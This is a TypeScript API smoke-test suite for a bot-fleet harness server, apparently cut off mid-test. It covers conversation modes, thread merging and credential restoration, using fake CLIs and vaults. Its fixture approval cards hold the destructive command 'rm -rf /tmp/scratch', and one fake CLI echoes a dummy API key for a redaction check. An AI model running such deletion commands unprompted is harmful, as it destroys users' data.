// API smoke test: boots the real harness server (node server/index.ts)
// against a throwaway home directory and exercises the HTTP surface the
// app depends on. The config pins one deliberately-unknown driver so the
// suite is deterministic with or without agent CLIs installed — and pins
// the shadow-instance behavior end to end while it's at it.
import type { ChildProcess } from "node:child_process";
import { createHash } from "node:crypto";
import { createServer, request, type Server } from "node:http";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { connect, type Socket } from "node:net";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { createInterface } from "node:readline";
import { fileURLToPath, pathToFileURL } from "node:url";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { z } from "zod";

import { removeTempDir, spawnDetached, waitForExit } from "./testing/cleanup.ts";
import { openSse } from "./testing/sse.ts";
import { IMAGE_MAX_BYTES } from "./attachments.ts";
import { CONTAINER_RUNTIME_DISABLED_MESSAGE } from "./container-runtime-guard.ts";
import { VPS_DEFAULT_CPUS, VPS_DEFAULT_MEMORY_GIB } from "./config.ts";
import { harnessReady } from "./testing/harness-ready.ts";
import { disableFakeVault, enableFakeVault, fakeVaultAvailable, startFakeInfisicalVault, vaultEnv, type FakeInfisicalVault } from "./testing/fake-infisical-vault.ts";
import { DOOMED_FAILURE_THRESHOLD } from "./doomed-dispatch.ts";

const SERVER_DIR = dirname(fileURLToPath(import.meta.url));
const ROOT = join(SERVER_DIR, "..");
const FAKE_CLAUDE_CLI = join(SERVER_DIR, "testing", "fake-claude-cli.ts");
const PORT = 18800 + Math.floor(Math.random() * 10_000);
const BASE = `http://127.0.0.1:${PORT}`;
const WEBHOOK_PORT = 39000 + Math.floor(Math.random() * 10_000);
const WEBHOOK_BASE = `http://127.0.0.1:${WEBHOOK_PORT}`;
const recordingFixture = {
  path: "/api/attachments/review-fixture.wav", mime: "audio/wav",
  transcript: "Original recognition", engine: "apple-on-device",
};
const recordingFixtureBytes = Buffer.from(
  "524946462600000057415645666d74201000000001000100401f0000803e00000200100064617461020000000000", "hex",
);

/** A webhook's signing secret lives in Infisical, so the route tests that
 *  create one need the fake vault; where no openssl runs, that pair skips. */
const vaultPossible = fakeVaultAvailable();
let vault: FakeInfisicalVault | null = null;

// The harness server runs as a child process, and its environment is built
// by hand rather than inherited, so it used to fall back to the machine's
// own zone while this process ran in whatever zone its environment named.
// The two then disagreed, and an assertion that compared the zone the server
// reported against the zone this process saw failed on any host whose
// environment did not match the machine's — which is every runner that sets
// TZ.  Pinning the child's zone to a fixed one, and asserting that same
// fixed zone, makes the pair independent of the host: the assertion still
// catches a server that ignores its own environment, and it no longer says
// anything about where the machine happens to be.
const CHILD_TIME_ZONE = "America/Chicago";

let child: ChildProcess;
/** stands in for the box provider so config saving never touches the network */
let boxStub: Server;
let boxStubPort = 0;
let boxTurnGate: Promise<void> | null = null;
let releaseBoxTurnGate: (() => void) | null = null;
let boxTurnRequests = 0;
let home: string;
let staticDir: string;
let fakeClaudeDump: string;
/** wrapper CLI that always crashes before a result — drives a real failover */
let fakeCrashCli: string;
/** wrapper CLI that returns a successful-looking quota message */
let fakeQuotaCli: string;
let fakeRejectCli: string;
/** wrapper CLI that returns ordinary prose containing former quota keywords */
let fakeQuotaProseCli: string;
/** happy CLI whose canned reply carries a fake API key - drives the SSE secret-redaction test */
let fakeSecretEchoCli: string;
/** happy CLI whose tool step carries real arguments and a real (secret-bearing) result */
let fakeToolIoCli: string;
/** successful subscription CLI that reports an API-equivalent cost */
let fakePricedClaudeCli: string;
/** quota CLI held behind a file gate so work can queue before completion */
let fakeGatedQuotaCli: string;
let fakeQuotaGate: string;
/** wrapper CLI whose version probe passes but strict-MCP help probe fails */
let fakeUnsupportedClaudeCli: string;
/** wrapper whose version probe can be held so fallback health stays pending */
let fakeSlowProbeCli: string;
let fakeSlowProbeGate: string;
let fakeSlowProbeStarted: string;
/** stands in for a host's `recall` CLI; its behaviour is switched per test
 * by writing a mode into ~/.botfleet/fake-recall-mode */
let fakeRecallCli: string;
let stderr = "";

const api = async (
  method: string,
  path: string,
  body?: unknown,
  init?: { signal?: AbortSignal },
): Promise<{ status: number; body: any }> => {
  const res = await fetch(`${BASE}${path}`, {
    method,
    headers: body ? { "content-type": "application/json" } : undefined,
    body: body ? JSON.stringify(body) : undefined,
    signal: init?.signal,
  });
  return { status: res.status, body: await res.json() };
};

/** Poll `read` until `ok` accepts what it returned (the event log is written
 * off the publish path, so it trails the stream by a moment). */
const vi_waitFor = async <T,>(read: () => T, ok: (value: T) => boolean, timeoutMs = 10_000): Promise<T> => {
  const deadline = Date.now() + timeoutMs;
  for (;;) {
    const value = read();
    if (ok(value) || Date.now() > deadline) return value;
    await new Promise((resolve) => setTimeout(resolve, 50));
  }
};

/** Abort in-flight `api()` fetches slightly before `expect.poll`'s deadline so
 *  a slow tick surfaces as the configured settle message instead of AbortError. */
const SETTLE_ABORT_SKEW_MS = 75;

/** Polls `read` until it satisfies, using vitest's own primitive.
 *
 *  The Windows runner is roughly a third slower than the others and its test
 *  files overlap more, so anything that asserts a settled instance state or a
 *  write landing *immediately* is a coin flip there and a certainty here.
 *
 *  `expect.poll`'s `interval` is a minimum gap between attempts, not an
 *  observation count: the runner keeps trying until `timeoutMs` elapses, and
 *  each `read()` can take arbitrarily long (a `GET /api/instances?fresh=1` on a
 *  busy fleet can consume the whole window on one tick).  Do not pass `fresh=1`
 *  on every tick — request it once before polling if a single re-probe is
 *  needed, then read the memoized snapshot.
 *
 *  `signal` is aborted `SETTLE_ABORT_SKEW_MS` before the poll deadline so a
 *  hung fetch is abandoned without racing Vitest's failure message.
 */
const settlesWithin = async (
  read: (opts: { signal: AbortSignal }) => Promise<boolean>,
  timeoutMs: number,
  intervalMs: number,
  what: string,
): Promise<void> => {
  const abort = new AbortController();
  const abortAtMs = Math.max(0, timeoutMs - SETTLE_ABORT_SKEW_MS);
  const timer = setTimeout(() => abort.abort(), abortAtMs);
  const message = `${what} did not settle within ${timeoutMs}ms`;
  try {
    await expect
      .poll(
        async () => {
          try {
            return await read({ signal: abort.signal });
          } catch (error) {
            if (error instanceof Error && error.name === "AbortError") return false;
            throw error;
          }
        },
        { timeout: timeoutMs, interval: intervalMs, message },
      )
      .toBe(true);
  } finally {
    clearTimeout(timer);
  }
};

/** windows-latest is slower and overlaps vitest files more; scale settle budgets there. */
const winSettleMs = (ms: number) => (process.platform === "win32" ? Math.round(ms * 2) : ms);

const uploadAvatar = async (mime = "image/png"): Promise<string> => {
  const response = await fetch(`${BASE}/api/attachments`, {
    method: "POST",
    headers: { "content-type": mime },
    body: new Uint8Array([0x89, 0x50, 0x4e, 0x47]),
  });
  expect(response.status).toBe(201);
  const saved = (await response.json()) as { path: string };
  const name = saved.path.replaceAll("\\", "/").split("/").pop();
  if (!name) throw new Error("attachment response did not include a filename");
  return `/api/attachments/${name}`;
};

const connectSocket = (path: string): Promise<Socket> => new Promise((resolve, reject) => {
  let retriesLeft = 40;
  const tryConnect = () => {
    const socket = connect(path);
    const onConnect = () => {
      socket.removeListener("error", onError);
      resolve(socket);
    };
    const onError = (error: NodeJS.ErrnoException) => {
      socket.removeListener("connect", onConnect);
      socket.destroy();
      if (error.code === "ENOENT" && retriesLeft-- > 0) return void setTimeout(tryConnect, 25);
      reject(error);
    };
    socket.once("connect", onConnect);
    socket.once("error", onError);
  };
  tryConnect();
});

const statusWithHeaders = (headers: Record<string, string>): Promise<number> =>
  new Promise((resolve, reject) => {
    const req = request({ hostname: "127.0.0.1", port: PORT, path: "/api/health", headers }, (res) => {
      res.resume();
      resolve(res.statusCode ?? 0);
    });
    req.on("error", reject);
    req.end();
  });

const writeFakeClaudeWrapper = (
  file: string,
  mode: "exit-early" | "hang" | "happy" | "quota" | "model-not-found",
  options: { keepDump?: boolean; quotaGate?: string; launchLog?: string; replyText?: string; toolIo?: boolean; replyGate?: { path: string; present: string; absent: string } } = {},
): string => {
  const lines = [
    "#!/usr/bin/env node",
    `process.env.FAKE_CLAUDE_MODE = ${JSON.stringify(mode)};`,
  ];
  if (options.launchLog) {
    lines.push(
      'const { appendFileSync } = await import("node:fs");',
      `if (!["--version", "--help", "auth"].includes(process.argv[2])) appendFileSync(${JSON.stringify(options.launchLog)}, "launch\\n");`,
    );
  }
  if (!options.keepDump) lines.push("delete process.env.FAKE_CLAUDE_DUMP;");
  if (options.quotaGate) {
    lines.push(`process.env.FAKE_CLAUDE_QUOTA_GATE = ${JSON.stringify(options.quotaGate)};`);
  }
  if (options.replyText) {
    lines.push(`process.env.FAKE_CLAUDE_REPLY = ${JSON.stringify(options.replyText)};`);
  }
  if (options.replyGate) {
    lines.push(`process.env.FAKE_CLAUDE_REPLY = (await import("node:fs")).existsSync(${JSON.stringify(options.replyGate.path)}) ? ${JSON.stringify(options.replyGate.present)} : ${JSON.stringify(options.replyGate.absent)};`);
  }
  if (options.toolIo) lines.push('process.env.FAKE_CLAUDE_TOOL_IO = "1";');
  lines.push(`await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`, "");
  writeFileSync(file, lines.join("\n"), { mode: 0o755 });
  return file;
};

beforeAll(async () => {
  home = mkdtempSync(join(tmpdir(), "omb-api-test-"));
  staticDir = join(home, "static");
  fakeClaudeDump = join(home, "fake-claude-dump.json");
  // A third engine whose CLI always crashes before producing a result. The
  // suite pins FAKE_CLAUDE_MODE=hang process-wide, so the only way to get one
  // instance to FAIL — and thus make a bot genuinely fail over onto another
  // instance — is to override the mode per CLI. FAKE_CLAUDE_DUMP is dropped
  // so this engine never clobbers the argv dump other tests assert on.
  fakeCrashCli = writeFakeClaudeWrapper(join(home, "fake-claude-crash"), "exit-early");
  fakeQuotaCli = writeFakeClaudeWrapper(join(home, "fake-claude-quota"), "quota");
  // A Claude CLI that rejects whatever model id it is given, the way the real
  // one answers a retired id: a synthetic model_not_found frame and a 404.
  fakeRejectCli = writeFakeClaudeWrapper(join(home, "fake-claude-reject"), "model-not-found");
  fakeQuotaProseCli = writeFakeClaudeWrapper(join(home, "fake-claude-quota-prose"), "happy", {
    replyText: "The subscription accounting review is complete.",
  });
  fakeSecretEchoCli = writeFakeClaudeWrapper(join(home, "fake-claude-secret-echo"), "happy", {
    replyText: "the key is api_key=ak9999999999999999999999999999999 as requested",
  });
  fakeToolIoCli = writeFakeClaudeWrapper(join(home, "fake-claude-tool-io"), "happy", { toolIo: true });
  fakePricedClaudeCli = join(home, "fake-claude-priced");
  writeFileSync(
    fakePricedClaudeCli,
    [
      "#!/usr/bin/env node",
      "delete process.env.FAKE_CLAUDE_MODE;",
      "delete process.env.FAKE_CLAUDE_DUMP;",
      `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
      "",
    ].join("\n"),
    { mode: 0o755 },
  );
  fakeQuotaGate = join(home, "fake-quota-gate");
  fakeGatedQuotaCli = writeFakeClaudeWrapper(
    join(home, "fake-claude-gated-quota"),
    "quota",
    { keepDump: true, quotaGate: fakeQuotaGate },
  );
  fakeUnsupportedClaudeCli = join(home, "fake-claude-unsupported");
  writeFileSync(
    fakeUnsupportedClaudeCli,
    [
      "#!/usr/bin/env node",
      'process.env.FAKE_CLAUDE_HELP = "unsupported";',
      `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
      "",
    ].join("\n"),
    { mode: 0o755 },
  );
  fakeSlowProbeCli = join(home, "fake-claude-slow-probe");
  fakeSlowProbeGate = join(home, "fake-slow-probe-gate");
  fakeSlowProbeStarted = join(home, "fake-slow-probe-started");
  writeFileSync(fakeSlowProbeGate, "release");
  writeFileSync(
    fakeSlowProbeCli,
    [
      "#!/usr/bin/env node",
      'const { appendFileSync, existsSync } = await import("node:fs");',
      `if (process.argv[2] === "--version" && !existsSync(${JSON.stringify(fakeSlowProbeGate)})) {`,
      `  appendFileSync(${JSON.stringify(fakeSlowProbeStarted)}, "probe\\n");`,
      `  while (!existsSync(${JSON.stringify(fakeSlowProbeGate)})) await new Promise((resolve) => setTimeout(resolve, 10));`,
      "}",
      "delete process.env.FAKE_CLAUDE_DUMP;",
      `await import(${JSON.stringify(pathToFileURL(FAKE_CLAUDE_CLI).href)});`,
      "",
    ].join("\n"),
    { mode: 0o755 },
  );
  // A stand-in for the operator's `recall` CLI.  "slow" sleeps past the old
  // 6s probe ceiling on purpose — that ceiling was under the real command's
  // measured cost, so a healthy corpus timed out on every single probe.
  fakeRecallCli = join(home, "fake-recall");
  writeFileSync(
    fakeRecallCli,
    [
      "#!/bin/sh",
      'mode=$(cat "$HOME/.botfleet/fake-recall-mode" 2>/dev/null || echo ok)',
      'stats=\'{"collection":"fake-corpus","points":42,"embedder_healthy":true,"status":"green"}\'',
      'case "$mode" in',
      "  slow) sleep 7; echo \"$stats\" ;;",
      '  fail) echo "recall: could not reach the embedder" >&2; exit 3 ;;',
      '  *) echo "$stats" ;;',
      "esac",
      "",
    ].join("\n"),
    { mode: 0o755 },
  );
  // a fleet of exactly one unknown driver: no CLI probes, no network
  mkdirSync(join(home, ".botfleet"), { recursive: true });
  mkdirSync(join(staticDir, "assets"), { recursive: true });
  writeFileSync(join(staticDir, "index.html"), "<!doctype html><title>Packaged BotFleet</title>");
  writeFileSync(join(staticDir, "assets", "smoke.css"), "body { color: white; }");
  writeFileSync(
    join(home, ".botfleet", "config.json"),
    JSON.stringify({
      instances: {
        ghost: { driver: "not-a-real-driver", displayName: "Ghost" },
        claude: { driver: "claudeAgent", displayName: "Fixture Claude", config: { cli: FAKE_CLAUDE_CLI } },
        // A SECOND live instance, so a fallback chain has a real cross-instance
        // target.  That is the case the stop bug hid in: after a failover the
        // bot record still names the original instance, so resolving one
        // adapter from bot.modelSelection stops the wrong engine.
        claude2: { driver: "claudeAgent", displayName: "Fixture Claude Two", config: { cli: FAKE_CLAUDE_CLI } },
        crasher: { driver: "claudeAgent", displayName: "Fixture Crasher", config: { cli: fakeCrashCli } },
        // A binary that does not exist: every dispatch to it fails setup
        // (spawn ENOENT surfaces as runtime.error with setup: true on an ACP
        // driver), which is what opens the doomed-dispatch breaker for real.
        deadCli: { driver: "grokAgent", displayName: "Fixture Dead CLI", config: { cli: join(home, "no-such-cli") } },
        quota: { driver: "claudeAgent", displayName: "Fixture Quota", enabled: false, config: { cli: fakeQuotaCli } },
        rejector: { driver: "claudeAgent", displayName: "Fixture Rejector", enabled: false, config: { cli: fakeRejectCli } },
        quotaProse: { driver: "claudeAgent", displayName: "Fixture Quota Prose", enabled: false, config: { cli: fakeQuotaProseCli } },
        secretEcho: { driver: "claudeAgent", displayName: "Fixture Secret Echo", enabled: false, config: { cli: fakeSecretEchoCli } },
        toolIo: { driver: "claudeAgent", displayName: "Fixture Tool IO", enabled: false, config: { cli: fakeToolIoCli } },
        pricedClaude: { driver: "claudeAgent", displayName: "Fixture Priced Claude", enabled: false, config: { cli: fakePricedClaudeCli } },
        gatedQuota: { driver: "claudeAgent", displayName: "Fixture Gated Quota", enabled: false, config: { cli: fakeGatedQuotaCli } },
        slowProbe: { driver: "claudeAgent", displayName: "Fixture Slow Probe", enabled: false, config: { cli: fakeSlowProbeCli } },
      },
    }),
  );
  writeFileSync(
    join(home, ".botfleet", "groups.json"),
    JSON.stringify([
      {
        id: "test-dm",
        threadId: "test-dm-thread",
        name: "Private channel",
        memberIds: ["test-bot-a", "test-bot-b"],
        defaultResponder: { kind: "mentions" },
        bulletin: "",
        unread: false,
        createdAt: 1,
        dm: true,
      },
      {
        id: "test-stranded-room",
        threadId: "test-stranded-room-thread",
        name: "Stranded room",
        memberIds: ["test-bot-a"],
        defaultResponder: { kind: "member", botId: "test-bot-a" },
        bulletin: "",
        unread: false,
        createdAt: 3,
      },
      {
        id: "test-cancel-room",
        threadId: "test-cancel-room-thread",
        name: "Cancel room",
        memberIds: ["test-bot-a"],
        defaultResponder: { kind: "member", botId: "test-bot-a" },
        bulletin: "",
        unread: false,
        createdAt: 4,
      },
      {
        id: "test-pinned-room",
        threadId: "test-pinned-room-thread",
        name: "Pinned room",
        memberIds: ["test-bot-a"],
        defaultResponder: { kind: "member", botId: "test-bot-a" },
        bulletin: "",
        unread: false,
        createdAt: 2,
        pinnedCwd: null,
      },
      {
        id: "test-recording-room",
        threadId: "test-recording-thread",
        name: "Recording review fixtures",
        memberIds: [],
        defaultResponder: { kind: "mentions" },
        bulletin: "",
        unread: false,
        createdAt: 40,
      },
      {
        id: "test-archive-recording-room",
        threadId: "test-archived-recording-thread",
        name: "Recording archive fixture",
        memberIds: [],
        defaultResponder: { kind: "mentions" },
        bulletin: "",
        unread: false,
        createdAt: 41,
      },
    ]),
  );
  const activeRecording = {
    id: "active-recording", at: 42, parentId: null, role: "user", kind: "text",
    text: "Published wording", recording: recordingFixture,
  };
  writeFileSync(join(home, ".botfleet", "messages-test-recording-thread.json"), JSON.stringify({
    activeLeafId: activeRecording.id,
    messages: [activeRecording, { ...activeRecording, id: "inactive-recording", at: 43 }],
  }));
  writeFileSync(join(home, ".botfleet", "messages-test-archived-recording-thread.json"), JSON.stringify({
    activeLeafId: "archived-recording",
    messages: [{ ...activeRecording, id: "archived-recording", at: 43 }],
  }));
  const recordingFixtureDirectory = join(home, ".botfleet", "attachments");
  mkdirSync(recordingFixtureDirectory, { recursive: true });
  writeFileSync(join(recordingFixtureDirectory, "review-fixture.wav"), recordingFixtureBytes);

  // A room transcript carrying an approval that outlived its turn: the card
  // is durable, but busyBotId is in-memory only and never survives a restart.
  writeFileSync(
    join(home, ".botfleet", "messages-test-stranded-room-thread.json"),
    JSON.stringify({
      activeLeafId: "stranded-card",
      messages: [
        {
          id: "stranded-card",
          at: 3,
          parentId: null,
          role: "bot",
          kind: "options",
          card: {
            title: "Approval needed",
            subtitle: "rm -rf /tmp/scratch",
            options: ["Allow", "Deny"],
            requestId: "stranded-request",
            tool: "Bash",
            allowKey: "Bash:rm",
          },
          from: { botId: "test-bot-a", name: "Test bot A", color: "purple" },
        },
      ],
    }),
  );

  // A room holding an approval nobody has answered yet, so "Cancel turn"
  // has something open to close.
  writeFileSync(
    join(home, ".botfleet", "messages-test-cancel-room-thread.json"),
    JSON.stringify({
      activeLeafId: "cancel-card",
      messages: [
        {
          id: "cancel-card",
          at: 4,
          parentId: null,
          role: "bot",
          kind: "options",
          card: {
            title: "Approval needed",
            subtitle: "rm -rf /tmp/scratch",
            options: ["Allow", "Deny"],
            requestId: "cancel-request",
            tool: "Bash",
            allowKey: "Bash:rm",
          },
          from: { botId: "test-bot-a", name: "Test bot A", color: "purple" },
        },
      ],
    }),
  );

  boxStub = createServer(async (req, res) => {
    if (req.url?.startsWith("/api/v3.1/tool_router/session")) {
      if (req.headers["x-api-key"] !== "ak_good") {
        res.writeHead(401, { "content-type": "application/json" });
        return res.end(JSON.stringify({ error: { message: "invalid project key" } }));
      }
      let raw = "";
      for await (const chunk of req) raw += chunk;
      const body = raw ? JSON.parse(raw) : {};
      res.writeHead(201, { "content-type": "application/json" });
      return res.end(JSON.stringify({
        session_id: "trs_config_test",
        mcp: { type: "http", url: "https://app.composio.dev/tool_router/v3/trs_config_test/mcp" },
        config: { user_id: body.user_id },
      }));
    }
    if (req.headers.authorization === "Bearer box_gate" && boxTurnGate) {
      boxTurnRequests += 1;
      await boxTurnGate;
    } else if (req.headers.authorization === "Bearer box_slow") {
      await new Promise((resolve) => setTimeout(resolve, 150));
    }
    const ok =
      req.headers.authorization === "Bearer box_good" ||
      req.headers.authorization === "Bearer box_slow" ||
      req.headers.authorization === "Bearer box_gate";
    res.writeHead(ok ? 200 : 401, { "content-type": "application/json" });
    res.end(JSON.stringify(ok ? { ok: true, boxes: [] } : { ok: false, code: "unauthorized" }));
  });
  await new Promise<void>((r) => boxStub.listen(0, "127.0.0.1", r));
  boxStubPort = (boxStub.address() as { port: number }).port;

  vault = await startFakeInfisicalVault();

  child = spawnDetached(process.execPath, [join(SERVER_DIR, "index.ts")], {
    cwd: ROOT,
    env: {
      ...(process.env.PATH ? { PATH: process.env.PATH } : {}),
      ...(process.env.SystemRoot ? { SystemRoot: process.env.SystemRoot } : {}),
      HOME: home,
      USERPROFILE: home,
      TZ: CHILD_TIME_ZONE,
      OMB_PORT: String(PORT),
      OMB_WEBHOOK_PORT: String(WEBHOOK_PORT),
      OMB_BOX_API: `http://127.0.0.1:${boxStubPort}`,
      OMB_COMPOSIO_API: `http://127.0.0.1:${boxStubPort}/api/v3.1`,
      OMB_STATIC_DIR: staticDir,
      FAKE_CLAUDE_MODE: "hang",
      FAKE_CLAUDE_DUMP: fakeClaudeDump,
      RECALL_CLI_PATH: fakeRecallCli,
      OMB_DISABLE_ANTIGRAVITY_QUOTA: "1",
      ...vaultEnv(vault),
    },
    stdio: ["ignore", "pipe", "pipe"],
  });
  child.stderr!.on("data", (c) => (stderr += c));

  const deadline = Date.now() + 45_000;
  for (;;) {
    try {
      if (await harnessReady(BASE)) break;
    } catch {
      /* not up yet */
    }
    if (Date.now() > deadline) throw new Error(`server never came up. stderr:\n${stderr}`);
    if (child.exitCode !== null) throw new Error(`server exited ${child.exitCode}. stderr:\n${stderr}`);
    await new Promise((r) => setTimeout(r, 150));
  }
  const boot = await api("GET", "/api/config");
  if (boot.body.conversationMode !== "simple") {
    throw new Error(`fresh home should default to simple, got ${String(boot.body.conversationMode)}`);
  }
  const solo = await api("POST", "/api/bots");
  const blocked = await api("POST", `/api/bots/${solo.body.bot.id}/tasks`, { title: "Side work" });
  if (blocked.status !== 409) {
    throw new Error(`simple mode should refuse extra conversations, got ${blocked.status}`);
  }
  const empty = await api("PATCH", "/api/conversation-mode", {});
  if (empty.status !== 400) throw new Error("empty conversation-mode patch should 400");
  const unknown = await api("PATCH", "/api/conversation-mode", { conversationMode: "threads" });
  if (unknown.status !== 400) throw new Error("unknown conversation-mode should 400");
  const asFleet = await api("PATCH", "/api/conversation-mode", { conversationMode: "fleet" });
  if (asFleet.status !== 200 || asFleet.body.conversationMode !== "projects") {
    throw new Error("leftover fleet should read as projects");
  }
  // The rest of this file exercises extra conversations, so stay in Projects.
}, 60_000);

  it("merges extra threads when switching to Simple with mergeThreads", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    const extra = await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Side work" });
    expect(extra.status).toBe(201);
    expect(extra.body.bot.tasks.length).toBeGreaterThan(1);

    const merged = await api("PATCH", "/api/conversation-mode", {
      conversationMode: "simple",
      mergeThreads: true,
    });
    expect(merged.status).toBe(200);
    expect(merged.body.conversationMode).toBe("simple");

    const after = await api("GET", "/api/bots");
    const fresh = after.body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(fresh.tasks).toHaveLength(1);

    const back = await api("PATCH", "/api/conversation-mode", { conversationMode: "projects" });
    expect(back.status).toBe(200);
    expect(back.body.conversationMode).toBe("projects");
  });

  it("folds every extra thread of one bot into the chosen one", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    const destination = bot.threadId;
    expect((await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Second" })).status).toBe(201);
    expect((await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Third" })).status).toBe(201);

    const merged = await api("POST", `/api/bots/${bot.id}/merge-threads`, { intoThreadId: destination });
    expect(merged.status).toBe(200);
    expect(merged.body.merged).toHaveLength(2);
    expect(merged.body.skipped).toEqual([]);
    // one conversation is left, and it is the one that was chosen
    expect(merged.body.bot.tasks).toHaveLength(1);
    expect(merged.body.bot.tasks[0].threadId).toBe(destination);
    expect(merged.body.bot.threadId).toBe(destination);

    const after = await api("GET", "/api/bots");
    const fresh = after.body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(fresh.tasks).toHaveLength(1);
  });

  it("refuses a merge-all with no destination, a foreign destination, or an unknown bot", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Side work" });
    const other = (await api("POST", "/api/bots")).body.bot;

    const missing = await api("POST", `/api/bots/${bot.id}/merge-threads`, {});
    expect(missing.status).toBe(400);
    const foreign = await api("POST", `/api/bots/${bot.id}/merge-threads`, { intoThreadId: other.threadId });
    expect(foreign.status).toBe(400);
    const unknown = await api("POST", "/api/bots/no-such-bot/merge-threads", { intoThreadId: bot.threadId });
    expect(unknown.status).toBe(404);

    // none of those refusals moved anything
    const after = await api("GET", "/api/bots");
    const fresh = after.body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(fresh.tasks.length).toBeGreaterThan(1);
  });

  it("validates the merge request before it reaches the store", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;

    // an unknown key is a typo, not a field to carry along
    const unknown = await api("POST", `/api/bots/${bot.id}/merge-threads`, {
      intoThreadId: bot.threadId,
      also: "x",
    });
    expect(unknown.status).toBe(400);
    // a thread id that is not a string, and one far longer than any id
    const wrongType = await api("POST", `/api/bots/${bot.id}/merge-threads`, { intoThreadId: 42 });
    expect(wrongType.status).toBe(400);
    const tooLong = await api("POST", `/api/bots/${bot.id}/merge-threads`, { intoThreadId: "x".repeat(200) });
    expect(tooLong.status).toBe(400);

    // and none of those refusals moved anything
    const after = await api("GET", "/api/bots");
    const fresh = after.body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    expect(fresh.tasks).toHaveLength(1);
  });

  it("answers a merge with the roster, not the whole transcript", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    await api("POST", `/api/bots/${bot.id}/tasks`, { title: "Second" });

    const merged = await api("POST", `/api/bots/${bot.id}/merge-threads`, { intoThreadId: bot.threadId });
    expect(merged.status).toBe(200);
    expect(merged.body.merged).toHaveLength(1);
    // A merged conversation can hold far more than one event frame
    // carries, so the answer carries the roster and leaves the transcript
    // to the paged endpoint.
    expect(merged.body.bot.messages).toBeUndefined();
    expect(merged.body.bot.tasks).toHaveLength(1);
  });

  it("tells a person how much conversation each thread holds", async () => {
    const created = await api("POST", "/api/bots");
    const bot = created.body.bot;
    const listed = await api("GET", "/api/bots");
    const fresh = listed.body.bots.find((candidate: { id: string }) => candidate.id === bot.id);
    for (const task of fresh.tasks) {
      expect(typeof task.messageCount).toBe("number");
    }
  });

afterAll(async () => {
  boxStub?.close();
  await vault?.close();
  // Upstream fixed this same Linux scratch-cleanup flake with an inline
  // retry loop; these helpers are that fix plus the cause — the retry AND
  // an exit that is actually waited for before the delete begins.
  await waitForExit(child, { signal: "SIGTERM" });
  await removeTempDir(home);
});

describe("harness HTTP API", () => {
  it("restores encrypted workspace credentials only through authenticated runtime memory", async () => {
    const owner = z.object({ nonce: z.string().min(1) }).parse(
      JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8")),
    );
    const restore = (body: unknown, nonce = owner.nonce) => fetch(`${BASE}/api/runtime/credentials`, {
      method: "POST", headers: { "content-type": "application/json", authorization: `Bearer ${nonce}` },
      body: JSON.stringify(body),
    });
    const configPath = join(home, ".botfleet", "config.json");
    const before = readFileSync(configPath, "utf8");
    expect((await restore({ xaiApiKey: "restore-sentinel" }, "wrong-owner")).status).toBe(401);
    expect((await restore({ PATH: "forbidden" })).status).toBe(400);
    expect(readFileSync(configPath, "utf8")).toBe(before);
    try {
      const response = await restore({ xaiApiKey: "restore-sentinel" });
      expect(response.status).toBe(200);
      expect(await response.json()).toEqual({ restored: ["xaiApiKey"], retained: [] });
      expect((await api("GET", "/api/config")).body.xai.configured).toBe(true);
      expect(readFileSync(configPath, "utf8")).toBe(before);
      const repeated = await restore({ xaiApiKey: "older-sentinel" });
      expect(await repeated.json()).toEqual({ restored: [], retained: ["xaiApiKey"] });
      expect(readFileSync(configPath, "utf8")).toBe(before);
      expect(stderr).not.toContain("restore-sentinel");
    } finally {
      await api("PUT", "/api/config?secretStorage=external", { xai: { key: "" } });
    }
  });

  it("refuses workspace credential restoration without interrupting active work", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const claude = (await api("GET", "/api/instances")).body.instances.find((i: { instanceId: string }) => i.instanceId === "claude");
    const bot = (await api("POST", "/api/bots")).body.bot;
    try {
      await api("PATCH", `/api/bots/${bot.id}`, { modelSelection: { instanceId: "claude", model: claude.models.default } });
      expect((await api("POST", `/api/bots/${bot.id}/messages`, { text: "hold this fixture turn" })).status).toBe(202);
      await expect.poll(async () => (await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy).toBe(true);
      const before = readFileSync(join(home, ".botfleet", "config.json"), "utf8");
      const response = await fetch(`${BASE}/api/runtime/credentials`, { method: "POST",
        headers: { "content-type": "application/json", authorization: `Bearer ${owner.nonce}` },
        body: JSON.stringify({ deepseekApiKey: "busy-sentinel" }) });
      expect(response.status).toBe(409);
      expect((await api("GET", "/api/config")).body.deepseek.configured).toBe(false);
      expect((await api("GET", "/api/bots?messages=0")).body.bots.find((b: { id: string }) => b.id === bot.id)?.busy).toBe(true);
      expect(readFileSync(join(home, ".botfleet", "config.json"), "utf8")).toBe(before);
    } finally {
      await api("POST", `/api/bots/${bot.id}/interrupt`, { threadId: bot.threadId });
      await api("DELETE", `/api/bots/${bot.id}`);
    }
  });

  it("counts other admissions and respects the update fence during workspace credential restoration", async () => {
    const owner = JSON.parse(readFileSync(join(home, ".botfleet", "harness-owner.json"), "utf8"));
    const authorization = { authorization: `Bearer ${owner.nonce}` };
    const created = await api("POST", "/api/instances", { name: "Admission restore", endpoint: "http://localhost:11498/v1", models: ["fixture"] });
    expect(created.status).toBe(201);
    const id = created.body.instanceId;
    const held = request({ hostname: "127.0.0.1", port: PORT, path: "/api/runtime/credentials", method: "POST",
      headers: { ...authorization, "content-type": "application/json", "content-length": "2" } });
